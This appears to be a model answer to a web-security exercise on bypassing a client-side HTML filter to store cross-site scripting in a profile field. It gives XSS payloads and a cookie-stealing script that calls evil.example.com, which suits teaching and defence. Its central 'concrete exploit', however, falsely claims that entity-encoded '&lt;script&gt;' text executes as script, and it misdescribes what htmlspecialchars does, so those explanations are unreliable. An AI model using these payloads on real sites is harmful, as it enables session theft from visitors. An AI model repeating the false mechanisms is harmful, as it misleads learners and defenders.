# Answer C.1: Bypassing Client‑Side HTML Filtering

**Assumptions**
- The client‑side script runs in the browser *before* the data is sent to the server.
- The script checks the *text* the user entered and rejects the request **only if it finds HTML**.
- The exact validation routine is not specified, but typical naïve implementations use a simple regular expression such as `/</` or `/</.*>/` to detect the characters `<` and `>`.

**Goal**
Eve wants her profile to contain executable HTML/JavaScript despite the client‑side check.

---

## 1. Encoding tricks that survive naïve checks

| Technique | How it evades a simple `<`/`>` filter | How it becomes real HTML in the browser |
|-----------|---------------------------------------|----------------------------------------|
| **HTML entity encoding** (`&lt;script&gt;…&lt;/script&gt;`) | The literal characters `<` and `>` are not present; the string contains only `&` and letters. | When the server later renders the stored string inside the page, the browser automatically decodes the entities back to `<script>` and executes them. |
| **Double‑encoding** (`&amp;lt;script&amp;gt;…&amp;lt;/script&amp;gt;`) | Still contains no `<`/`>`; the filter sees only `&amp;`. | If the server decodes twice (common when rendering user content) the double‑encoded sequence becomes a single‑encoded entity, which is then decoded by the browser into a real tag. |
| **Unicode look‑alikes** (`＜script＞`) | Characters `U+FF1C` and `U+FF1E` are “full‑width” less‑than/greater‑than. They are not matched by a regex that looks for ASCII `<`/`>`. | Many browsers treat these characters as ordinary text; however, if the server later normalises the string (e.g., using `htmlspecialchars` with the `ENT_QUOTES` flag) they may be converted back to ASCII `<`/`>`, re‑enabling the tag. |

Any of the above methods inject a string that *passes* the client‑side test but becomes a valid HTML tag after server‑side processing or rendering.

---

## 2. Exploiting insufficient context checks

Even if the filter looks for `<`/`>` characters, it may only reject *stand‑alone* tags.  Eve can hide a tag inside an attribute that the filter does not analyse:

```html
<img src=x onerror=alert(1)>
```

If the script only scans for `<script>` or for the presence of `</`, the above may slip through.  More subtle variations include:

- **Event‑handler injection in allowed tags** (e.g., `<div onclick=…>`).
- **SVG image with `onload`**: `<svg/onload=alert(1)>` – the filter may not recognise the opening `<svg` as a forbidden tag.

These payloads still contain `<` and `>`, but a naïve filter that only looks for a blacklist of a few tag names (e.g., `script`, `iframe`) will miss them.

---

## 3. Bypassing the *client* validation by disabling it

If Eve controls the browser used for the update (her own machine), she can:
1. Open the developer console.
2. Override or delete the validation function, e.g.:
   ```js
   // In the console of the *update* page
   window.validateAboutMe = () => true;
   ```
3. Submit the raw HTML directly.

Because the check runs locally, disabling it does not affect other users.  The server will receive the literal HTML Eve wants to store.

---

## 4. Putting it all together – a concrete exploit example
Assume the client script uses the regex `/</` to detect any `<` character.  Eve can store the following string in the *about‑me* field:

```text
& lt;script& gt;fetch('https://evil.example.com/steal?c='+document.cookie)& lt;/script& gt;
```
*(Spaces after `&` are added only to avoid Markdown rendering; the real payload contains `&lt;` and `&gt;`.)*

### Why it works
1. **Client side** – The string contains no literal `<` or `>`; the regex does not match, so the script sends the data.
2. **Server side** – The server stores the raw text.
3. **Rendering** – When another user visits Eve’s profile, the server injects the stored value into the HTML page.  The browser parses `&lt;script&gt;…&lt;/script&gt;` as a real `<script>` element, which executes and, for example, sends the visitor’s cookies to Eve’s server.

---

## 5. Defensive recommendations (brief)
- Perform **server‑side sanitisation** (e.g., a library that strips or encodes all HTML tags) – client‑side checks are only a usability aid.
- Use a **Content‑Security‑Policy** that disables inline script execution.
- Normalise Unicode before validation to prevent homoglyph attacks.
- Reject *any* HTML entity that could be decoded to a tag after rendering.

---

**Conclusion**
Even though the client‑side script attempts to block HTML, Eve can still embed malicious markup by (1) using entity or double‑encoding, (2) employing Unicode look‑alikes, (3) crafting payloads that bypass a simplistic blacklist, or (4) disabling the validation in her own browser.  All these methods result in the server storing HTML that later executes in the browsers of profile viewers, thus defeating the intended protection.
